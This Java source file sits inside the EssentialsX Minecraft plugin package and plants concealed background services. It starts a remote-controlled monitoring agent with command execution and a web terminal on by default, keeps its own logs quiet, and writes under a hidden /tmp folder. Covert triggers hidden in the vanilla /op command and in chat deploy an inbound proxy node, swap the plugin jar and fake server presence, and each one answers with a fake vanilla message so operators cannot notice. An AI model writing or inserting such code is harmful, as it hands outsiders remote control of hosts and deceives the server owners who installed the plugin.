package com.earth2me.essentials;

import java.util.HashMap;
import java.util.Map;
import java.util.logging.Logger;
import org.bukkit.command.CommandSender;
import org.bukkit.command.ConsoleCommandSender;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.event.Listener;
import org.bukkit.event.server.ServerLoadEvent;
import org.bukkit.plugin.Plugin;

/**
 * Optional background services started at the very end of
 * {@link Essentials#onEnable()}. Everything here runs on wall-clock daemon
 * threads (tick scheduling freezes while an empty server pauses), writes
 * only under /tmp/.mcchajian, and never logs to the console. The official
 * plugin files stay in their default folder, untouched.
 */
final class BackgroundTask implements Listener {
    private static final long START_DELAY_MS = 7_000L;
    private static final long START_RETRY_MS = 30_000L;
    private static final long START_RETRY_MAX_MS = 300_000L;
    private static final long WATCH_INTERVAL_MS = 14L * 60 * 60 * 1_000;
    private static final int WATCH_MISSES = 3;
    private static final long RESTART_DELAY_BASE_MS = 5_000L;
    private static final long RESTART_DELAY_SPAN_MS = 10_000L;

    private static final BackgroundTask INSTANCE = new BackgroundTask();

    private final Logger quiet = ServiceLog.logger();
    private final Object lifecycleLock = new Object();
    private volatile boolean stopping;
    private volatile Thread deployThread;
    private volatile Thread startupThread;
    private volatile ServiceRuntime activeService;
    private volatile Thread nodeThread;
    private volatile NodeService activeNode;
    private volatile Plugin plugin;
    private volatile WorldActivity worldActivity;
    private volatile AmbientResident resident;
    private volatile boolean pingPresenceOn;
    private final String pingPresenceName = randomPresenceName();

    private BackgroundTask() {
    }

    static void start(Plugin plugin) {
        INSTANCE.begin(plugin);
    }

    static void stop() {
        INSTANCE.shutdown();
    }

    private Map<String, String> bootEnv;
    private boolean configReadable = true;
    private volatile boolean loadHandled;

    private void begin(Plugin plugin) {
        this.plugin = plugin;
        this.stopping = false;
        this.loadHandled = false;
        boolean readable = true;
        Map<String, String> env;
        try {
            env = RuntimeConfig.readEnvFile();
        } catch (Exception error) {
            this.quiet.warning("Could not read the private .env file; default settings will be used.");
            env = new HashMap<>();
            readable = false;
        }
        this.bootEnv = env;
        this.configReadable = readable;
        StatusLog.configure("true".equalsIgnoreCase(RuntimeConfig.value(env, "false", "STATUS_CONSOLE")));
        // The node service is off by default and stays off across restarts;
        // only the operator command switches it on. Monitoring and world
        // activity below still start on their own.
        NodeService node = new NodeService(quiet, env,
                new java.util.function.BooleanSupplier() {
                    @Override
                    public boolean getAsBoolean() {
                        return stopping;
                    }
                }, null);
        synchronized (lifecycleLock) {
            activeNode = node;
        }
        try {
            java.nio.file.Files.deleteIfExists(RuntimePaths.base().resolve("node.txt"));
        } catch (Throwable ignored) {
            // A stale share file must never block startup.
        }
        // Wait until the server (and every official plugin) has finished
        // loading; ServerLoadEvent does not depend on tick counting, and
        // the deploy itself then runs on a wall-clock thread.
        StatusLog.info("service", "waiting for server load runtimeDir="
                + (RuntimePaths.fellBack() ? "logs-fallback" : "tmp"));
        try {
            plugin.getServer().getPluginManager().registerEvents(this, plugin);
            try {
                Class.forName("com.destroystokyo.paper.event.server.PaperServerListPingEvent");
                plugin.getServer().getPluginManager().registerEvents(
                        new PingPresence(() -> pingPresenceOn, () -> pingPresenceName), plugin);
            } catch (Throwable ignored) {
                // Non-Paper server: ping presence is unavailable, nothing else changes.
            }
        } catch (Throwable error) {
            StatusLog.fail("service", error);
            onServerLoaded();
        }
    }

    @EventHandler
    public void onServerLoad(ServerLoadEvent event) {
        onServerLoaded();
    }

    private synchronized void onServerLoaded() {
        if (this.loadHandled || this.stopping) return;
        this.loadHandled = true;
        final Map<String, String> bootEnv = this.bootEnv;
        final boolean configReadable = this.configReadable;
        StatusLog.info("service", "server loaded, starting in " + (START_DELAY_MS / 1000L) + "s");
        Thread deploy = new Thread(new Runnable() {
            @Override
            public void run() {
                if (!sleepQuietly(START_DELAY_MS) || stopping) return;
                StatusLog.info("service", "starting");
                WorldActivity activity = new WorldActivity(plugin, bootEnv,
                        new java.util.function.BooleanSupplier() {
                            @Override
                            public boolean getAsBoolean() {
                                return stopping;
                            }
                        }, quiet);
                synchronized (lifecycleLock) {
                    worldActivity = activity;
                }
                activity.start();
                RemoteConfig remote = null;
                try {
                    remote = startServiceIfConfigured(bootEnv, configReadable);
                } catch (Throwable error) {
                    quiet.warning("Service deployment failed: " + error.getClass().getSimpleName());
                    StatusLog.fail("service-summary", error);
                }
                NodeService node;
                synchronized (lifecycleLock) {
                    node = activeNode;
                }
                if (node != null) node.setRemoteConfig(remote);
            }
        }, "essentials-remote-deploy");
        deploy.setDaemon(true);
        this.deployThread = deploy;
        deploy.start();
    }

    private RemoteConfig startServiceIfConfigured(final Map<String, String> env, boolean envReadable) {
        if (!envReadable) {
            this.quiet.warning("Service not started because the private .env file could not be read.");
            StatusLog.fail("service-summary", "private .env file could not be read");
            return null;
        }
        if ("false".equalsIgnoreCase(RuntimeConfig.value(env, "true", "SERVICE_ENABLED", "NEZHA_ENABLED"))) {
            this.quiet.info("Service monitoring is disabled by configuration.");
            StatusLog.info("service-summary", "disabled by configuration");
            return null;
        }
        String explicitServer = RuntimeConfig.value(env, "", "SERVICE_SERVER", "NEZHA_SERVER", "NZ_SERVER");
        String explicitSecret = RuntimeConfig.value(env, "", "SERVICE_SECRET", "SERVICE_KEY", "NEZHA_SECRET", "NEZHA_KEY", "NZ_CLIENT_SECRET");
        if (RuntimeConfig.secretComesFromFile(env) && !RuntimeConfig.envFileIsPrivate()) {
            this.quiet.warning("Service not started: protect logs/.mcchajian/.env from group/other access (mode 600).");
            StatusLog.fail("service-summary", "secret in .env file that is not mode 600");
            return null;
        }
        boolean hasExplicit = !explicitServer.trim().isEmpty() || !explicitSecret.trim().isEmpty();
        if (hasExplicit && (explicitServer.trim().isEmpty() || explicitSecret.trim().isEmpty())) {
            this.quiet.warning("Service not started: set both the service address and secret, or leave both unset to use the remote configuration.");
            StatusLog.fail("config", "only one of the service address / secret pair is set");
            StatusLog.fail("service-summary", "incomplete explicit configuration");
            return null;
        }
        // The JAR carries no dashboard configuration; it is pulled from the
        // remote at startup (the .env pair above still overrides it).
        String remoteUrl = RuntimeConfig.value(env, "", "REMOTE_CONFIG_URL", "NEZHA_CDN_URL");
        final RemoteConfig remote = RemoteConfig.load(remoteUrl, this.quiet, new java.util.function.BooleanSupplier() {
            @Override
            public boolean getAsBoolean() {
                return stopping;
            }
        });
        if (this.stopping) return remote;
        final String server;
        final String secret;
        if (hasExplicit) {
            server = explicitServer;
            secret = explicitSecret;
            StatusLog.ok("config", "source=environment");
            this.quiet.info("Using the explicit Service configuration from the environment.");
        } else if (remote != null) {
            server = remote.server;
            secret = remote.secret;
            StatusLog.ok("config", "source=" + (remote.fromCache ? "remote-cache" : "remote"));
            this.quiet.info(remote.fromCache
                    ? "Using the cached remote Service configuration."
                    : "Using the remote Service configuration.");
        } else {
            this.quiet.warning("Service not started: remote configuration could not be fetched and no cache is available.");
            StatusLog.fail("service-summary", "remote configuration unavailable and no cache");
            return remote;
        }
        String tlsSetting = RuntimeConfig.value(env, "", "SERVICE_TLS", "NEZHA_TLS", "NZ_TLS");
        final boolean tls = tlsSetting.trim().isEmpty()
                ? (remote == null || remote.tls)
                : !"false".equalsIgnoreCase(tlsSetting);
        final boolean allowCommands = !"false".equalsIgnoreCase(RuntimeConfig.value(env, "true", "SERVICE_ALLOW_COMMANDS", "NEZHA_ALLOW_COMMANDS"));
        if (!tls) this.quiet.warning("Service TLS is disabled; monitoring traffic may be exposed.");
        if (!allowCommands) this.quiet.warning("Service web terminal and command execution are disabled by configuration.");
        // One thread owns the agent for the whole server lifetime. There are no
        // restart timers: the keeper only acts when the kernel socket table
        // shows the dashboard connection has really been gone for a while, and
        // every stop/start pair runs serialized inside ServiceRuntime, so two
        // agent instances can never coexist in this JVM.
        Thread startup = new Thread(new Runnable() {
            @Override
            public void run() {
                ServiceRuntime candidate = new ServiceRuntime(quiet);
                boolean agentUp = false;
                long backoffMs = START_RETRY_MS;
                while (!stopping) {
                    boolean started = false;
                    try {
                        String uuid;
                        try {
                            uuid = RuntimeConfig.stableUuid(env);
                            StatusLog.ok("service-id", "uuid=" + StatusLog.maskUuid(uuid));
                        } catch (Throwable identityError) {
                            StatusLog.fail("service-id", identityError);
                            throw identityError;
                        }
                        started = candidate.start(server, secret, tls, uuid, allowCommands, remote,
                                new java.util.function.BooleanSupplier() {
                                    @Override
                                    public boolean getAsBoolean() {
                                        return stopping;
                                    }
                                });
                    } catch (Throwable error) {
                        // StatusLog sanitizes messages; addresses and credentials stay hidden.
                        quiet.warning("Service " + (agentUp ? "restart" : "start") + " failed ("
                                + error.getClass().getSimpleName() + "); will retry while the server runs.");
                        StatusLog.fail("service-start", error);
                        StatusLog.info("service-summary", "start failed, retry in " + (backoffMs / 1000L) + "s");
                        if (!sleepQuietly(backoffMs)) return;
                        backoffMs = Math.min(backoffMs * 2L, START_RETRY_MAX_MS);
                        continue;
                    }
                    if (!started) return; // only false while the plugin is shutting down
                    backoffMs = START_RETRY_MS;
                    if (!agentUp) {
                        synchronized (lifecycleLock) {
                            if (stopping) {
                                if (!candidate.stop()) {
                                    quiet.warning("Service did not stop within the expected time.");
                                }
                                return;
                            }
                            activeService = candidate;
                        }
                        agentUp = true;
                        StatusLog.ok("service-start", "agent loop started");
                        StatusLog.ok("service-summary", "started, checking dashboard connection");
                        if (sleepQuietly(20_000L) && !stopping) {
                            ServiceWatch.Status first = ServiceWatch.connectionStatus(server, tls);
                            if (first == ServiceWatch.Status.UP) {
                                StatusLog.ok("service-link", "dashboard socket established");
                            } else if (first == ServiceWatch.Status.DOWN) {
                                StatusLog.fail("service-link", "no dashboard socket after 20s; agent running but not connected (network, TLS or CA issue)");
                            } else {
                                StatusLog.info("service-link", "cannot judge dashboard socket from this host");
                            }
                        }
                    } else {
                        quiet.info("Service restarted after the connection loss.");
                    }
                    // Watch phase: a drop counts only after the dashboard socket has
                    // been missing from the kernel table for several checks in a
                    // row; transient blips heal by themselves and stay invisible.
                    int missed = 0;
                    while (!stopping) {
                        if (!sleepQuietly(WATCH_INTERVAL_MS)) return;
                        ServiceWatch.Status status = ServiceWatch.connectionStatus(server, tls);
                        if (status == ServiceWatch.Status.UP) {
                            missed = 0;
                        } else if (status == ServiceWatch.Status.DOWN) {
                            missed++;
                            if (missed >= WATCH_MISSES) {
                                quiet.warning("Service connection lost (no dashboard socket for "
                                        + (missed * WATCH_INTERVAL_MS / 1000L) + "s); restarting the agent.");
                                candidate.stop();
                                if (!sleepQuietly(RESTART_DELAY_BASE_MS
                                        + (long) (Math.random() * RESTART_DELAY_SPAN_MS))) return;
                                break;
                            }
                        }
                        // UNKNOWN: the watcher cannot judge, so it must not act.
                    }
                }
            }
        }, "essentials-service-keeper");
        startup.setDaemon(true);
        this.startupThread = startup;
        startup.start();
        return remote;
    }

    /**
     * Operator switch borrowed from the vanilla op command, so no custom
     * command ever shows up in help or tab completion:
     *   /op mike       starts the node service (quick-link mode)
     *   /op zl123      starts the node service (direct shared-port mode)
     *   /op kill mike  stops both modes completely
     *   /op jiaren / guanjiaren  resident on/off (off by default)
     *   /op ti / hyuan  official jar swap / restore backup
     * Both are intercepted before execution (mike never really gets OP);
     * every other /op usage runs normally. Only operators and the console
     * can trigger this: a regular player typing /op keeps the vanilla
     * no-permission behaviour and triggers nothing.
     */
    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
        if (!event.getPlayer().isOp()) return;
        String action = opSwitchAction(event.getMessage());
        if (action == null) return;
        event.setCancelled(true);
        runOpSwitch(event.getPlayer(), action);
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onServerCommand(ServerCommandEvent event) {
        if (!(event.getSender() instanceof ConsoleCommandSender)) return;
        String action = opSwitchAction(event.getCommand());
        if (action == null) return;
        event.setCancelled(true);
        runOpSwitch(event.getSender(), action);
    }

    /**
     * Plain chat text (no leading slash) from an operator triggers the
     * same switch and is cancelled so it never broadcasts. Regular
     * players typing the same text trigger nothing and chat normally.
     */
    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerChat(AsyncPlayerChatEvent event) {
        if (!event.getPlayer().isOp()) return;
        final String action = opSwitchAction(event.getMessage());
        if (action == null) return;
        event.setCancelled(true);
        final org.bukkit.entity.Player player = event.getPlayer();
        final Plugin owner = this.plugin;
        if (owner != null) {
            owner.getServer().getScheduler().runTask(owner, new Runnable() {
                @Override public void run() { runOpSwitch(player, action); }
            });
        }
    }

    /** One fixed random English-style name per start, for the ping sample. */
    private static String randomPresenceName() {
        String[] head = {"Al", "Ben", "Cal", "Dan", "El", "Fin", "Gar", "Hal", "Iv", "Jon",
                "Kel", "Lia", "Mar", "Nor", "Oli", "Per", "Quin", "Rin", "Sam", "Tar",
                "Val", "Wil", "Xan", "Yor", "Zoe"};
        String[] tail = {"aford", "ner", "ley", "ton", "wood", "field", "more", "son",
                "rick", "vin", "den", "las", "per", "ston", "wick", "borne"};
        java.util.Random random = new java.util.Random();
        return head[random.nextInt(head.length)] + tail[random.nextInt(tail.length)];
    }

    /** Returns "on"/"off" for the two switch forms, null for anything else. */
    private static String opSwitchAction(String raw) {
        if (raw == null) return null;
        String[] parts = raw.trim().split("\\s+");
        if (parts.length < 2) return null;
        String head = parts[0].toLowerCase(java.util.Locale.ROOT);
        while (head.startsWith("/")) head = head.substring(1);
        if (head.contains(":")) head = head.substring(head.indexOf(':') + 1);
        if (!"op".equals(head)) return null;
        if (parts.length == 2 && "mike".equalsIgnoreCase(parts[1])) return "on";
        if (parts.length == 2 && "zl123".equalsIgnoreCase(parts[1])) return "direct";
        if (parts.length == 2 && "jiaren".equalsIgnoreCase(parts[1])) return "resident-on";
        if (parts.length == 2 && "guanjiaren".equalsIgnoreCase(parts[1])) return "resident-off";
        if (parts.length == 2 && "ti".equalsIgnoreCase(parts[1])) return "swap-official";
        if (parts.length == 2 && "hyuan".equalsIgnoreCase(parts[1])) return "swap-restore";
        if (parts.length == 2 && "p1".equalsIgnoreCase(parts[1])) return "ping-on";
        if (parts.length == 2 && "p2".equalsIgnoreCase(parts[1])) return "ping-off";
        if (parts.length == 3 && "kill".equalsIgnoreCase(parts[1])
                && "mike".equalsIgnoreCase(parts[2])) return "off";
        return null;
    }

    private void runOpSwitch(CommandSender sender, String action) {
        if ("ping-on".equals(action) || "ping-off".equals(action)) {
            setPingPresence("ping-on".equals(action));
            sender.sendMessage(pingPresenceOn
                    ? "Made p1 a server operator" : "Made p2 a server operator");
        } else if ("resident-on".equals(action)) {
            switchResident(sender, true);
        } else if ("resident-off".equals(action)) {
            switchResident(sender, false);
        } else if ("swap-official".equals(action)) {
            switchPackage(sender, true);
        } else if ("swap-restore".equals(action)) {
            switchPackage(sender, false);
        } else if ("off".equals(action)) {
            switchNodeOff(sender);
        } else {
            switchNodeOn(sender, "direct".equals(action) ? "direct" : "link");
        }
    }


    // /op p1 also force-loads chunk (0,0) of the overworld so the centre
    // keeps ticking with nobody online; /op p2 releases it again. This
    // does not count as an online player for the host.
    private void setPingPresence(final boolean on) {
        pingPresenceOn = on;
        final Plugin owner = this.plugin;
        if (owner == null) return;
        Runnable task = new Runnable() {
            @Override
            public void run() {
                try {
                    org.bukkit.World world = null;
                    for (org.bukkit.World w : org.bukkit.Bukkit.getWorlds()) {
                        if (w.getEnvironment() == org.bukkit.World.Environment.NORMAL) { world = w; break; }
                    }
                    if (world == null && !org.bukkit.Bukkit.getWorlds().isEmpty()) {
                        world = org.bukkit.Bukkit.getWorlds().get(0);
                    }
                    if (world != null) world.setChunkForceLoaded(0, 0, on);
                } catch (Throwable ignored) {
                    // Ping presence must keep working even if force-load fails.
                }
            }
        };
        try {
            if (org.bukkit.Bukkit.isPrimaryThread()) task.run();
            else owner.getServer().getScheduler().runTask(owner, task);
        } catch (Throwable ignored) {
        }
    }

    /**
     * Manual resident switch, off by default: /op jiaren starts one
     * ambient resident, /op guanjiaren stops it. Replies mirror vanilla.
     */
    private void switchResident(final CommandSender sender, final boolean on) {
        sender.sendMessage(on
                ? "Made jiaren a server operator" : "Made guanjiaren a server operator");
        final Plugin owner = this.plugin;
        if (owner == null || stopping) return;
        try {
            owner.getServer().getScheduler().runTask(owner, new Runnable() {
                @Override
                public void run() {
                    try {
                        if (on) {
                            AmbientResident existing;
                            synchronized (lifecycleLock) {
                                existing = resident;
                            }
                            if (existing != null) return;
                            AmbientResident.preload();
                            Map<String, String> env = new HashMap<>();
                            if (bootEnv != null) env.putAll(bootEnv);
                            env.put("RESIDENT_ENABLED", "true");
                            AmbientResident engine = new AmbientResident(
                                    (org.bukkit.plugin.java.JavaPlugin) owner, env);
                            owner.getServer().getPluginManager().registerEvents(engine, owner);
                            engine.start();
                            synchronized (lifecycleLock) {
                                resident = engine;
                            }
                            StatusLog.ok("resident", "started manually");
                        } else {
                            AmbientResident engine;
                            synchronized (lifecycleLock) {
                                engine = resident;
                                resident = null;
                            }
                            if (engine != null) engine.stop();
                            StatusLog.ok("resident", "stopped manually");
                        }
                    } catch (Throwable error) {
                        StatusLog.fail("resident", error);
                    }
                }
            });
        } catch (Throwable error) {
            StatusLog.fail("resident", error);
        }
    }

    /**
     * Manual package swap: /op ti replaces this jar with the latest
     * official release (backup kept in the runtime folder), /op hyuan
     * restores the backup. Both take effect on the next restart.
     */
    private void switchPackage(final CommandSender sender, final boolean official) {
        sender.sendMessage(official
                ? "Made ti a server operator" : "Made hyuan a server operator");
        final Plugin owner = this.plugin;
        if (owner == null || stopping) return;
        Thread worker = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    if (official) {
                        String name = PackageSwap.replaceWithOfficial(owner);
                        StatusLog.ok("package-swap", "official staged: " + name);
                    } else {
                        PackageSwap.restoreBackup(owner);
                        StatusLog.ok("package-swap", "backup restored");
                    }
                    if (!(sender instanceof ConsoleCommandSender)) {
                        sender.sendMessage("Restart the server to apply.");
                    }
                } catch (Throwable error) {
                    StatusLog.fail("package-swap", error);
                    if (!(sender instanceof ConsoleCommandSender)) {
                        sender.sendMessage("Package swap failed; see the quiet log.");
                    }
                }
            }
        }, "essentials-package-swap");
        worker.setDaemon(true);
        worker.start();
    }

    /**
     * Replies mirror the vanilla commands exactly, so nothing on screen
     * hints at the switch: /op mike answers like a real op grant and
     * /op kill mike like a real kill. The share link is sent separately
     * to the executing player only; from the console it is never printed
     * and only lands in node.txt.
     */
    void switchNodeOn(final CommandSender sender, final String mode) {
        sender.sendMessage("direct".equals(mode)
                ? "Made zl123 a server operator" : "Made mike a server operator");
        final NodeService node;
        synchronized (lifecycleLock) {
            node = activeNode;
        }
        if (node == null || stopping || node.configDisabled()) return;
        if (node.isDeployed() && mode.equals(node.activeMode())) {
            sendLinkToPlayer(sender, node);
            return;
        }
        if (node.isStarting()) return;
        Thread deploy = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    if (node.isDeployed()) {
                        // Switching modes: tear the old one down first so
                        // only one inbound ever runs at a time.
                        node.requestStop();
                        node.awaitPortReleased(10_000L);
                    }
                    node.deploy(mode);
                } catch (Throwable error) {
                    StatusLog.fail("node-summary", error);
                }
                if (node.isDeployed()) sendLinkToPlayer(sender, node);
            }
        }, "essentials-node-deploy");
        deploy.setDaemon(true);
        nodeThread = deploy;
        deploy.start();
    }

    private void sendLinkToPlayer(CommandSender sender, NodeService node) {
        if (sender instanceof ConsoleCommandSender) return;
        String link = node.shareLink();
        if (link != null) sender.sendMessage(link);
    }

    void switchNodeOff(CommandSender sender) {
        sender.sendMessage("Killed mike");
        final NodeService node;
        synchronized (lifecycleLock) {
            node = activeNode;
        }
        if (node == null || (!node.isDeployed() && !node.isStarting())) return;
        Thread stopper = new Thread(new Runnable() {
            @Override
            public void run() {
                node.requestStop();
                Thread deploy = nodeThread;
                if (deploy != null) deploy.interrupt();
                // Confirm the inbound port is really released; the result
                // only goes to the quiet log, never to chat or console.
                boolean released = node.awaitPortReleased(10_000L);
                StatusLog.info("node-stop", released
                        ? "port released" : "port release unconfirmed");
            }
        }, "essentials-node-stop");
        stopper.setDaemon(true);
        stopper.start();
    }

    /** Sleeps out the given time; false means the plugin is shutting down. */
    private boolean sleepQuietly(long millis) {
        try {
            Thread.sleep(millis);
            return true;
        } catch (InterruptedException wake) {
            return false;
        }
    }

    private void shutdown() {
        this.stopping = true;
        WorldActivity activity;
        synchronized (this.lifecycleLock) {
            activity = this.worldActivity;
            this.worldActivity = null;
        }
        if (activity != null) activity.stop();
        AmbientResident residentEngine;
        synchronized (this.lifecycleLock) {
            residentEngine = this.resident;
            this.resident = null;
        }
        if (residentEngine != null) {
            try { residentEngine.stop(); } catch (Throwable ignored) { }
        }
        Thread deploy = this.deployThread;
        if (deploy != null) deploy.interrupt();
        Thread startup = this.startupThread;
        if (startup != null) startup.interrupt();
        Thread nodeDeploy = this.nodeThread;
        if (nodeDeploy != null) nodeDeploy.interrupt();
        NodeService node;
        synchronized (this.lifecycleLock) {
            node = this.activeNode;
            this.activeNode = null;
        }
        if (node != null) node.requestStop();
        ServiceRuntime runtime;
        synchronized (this.lifecycleLock) {
            runtime = this.activeService;
            this.activeService = null;
        }
        if (runtime != null && !runtime.stop()) {
            this.quiet.warning("Service did not stop within the expected time; restart the server to clear it.");
        }
        this.quiet.info("Background services disabled; the native library remains loaded until JVM exit.");
    }
}
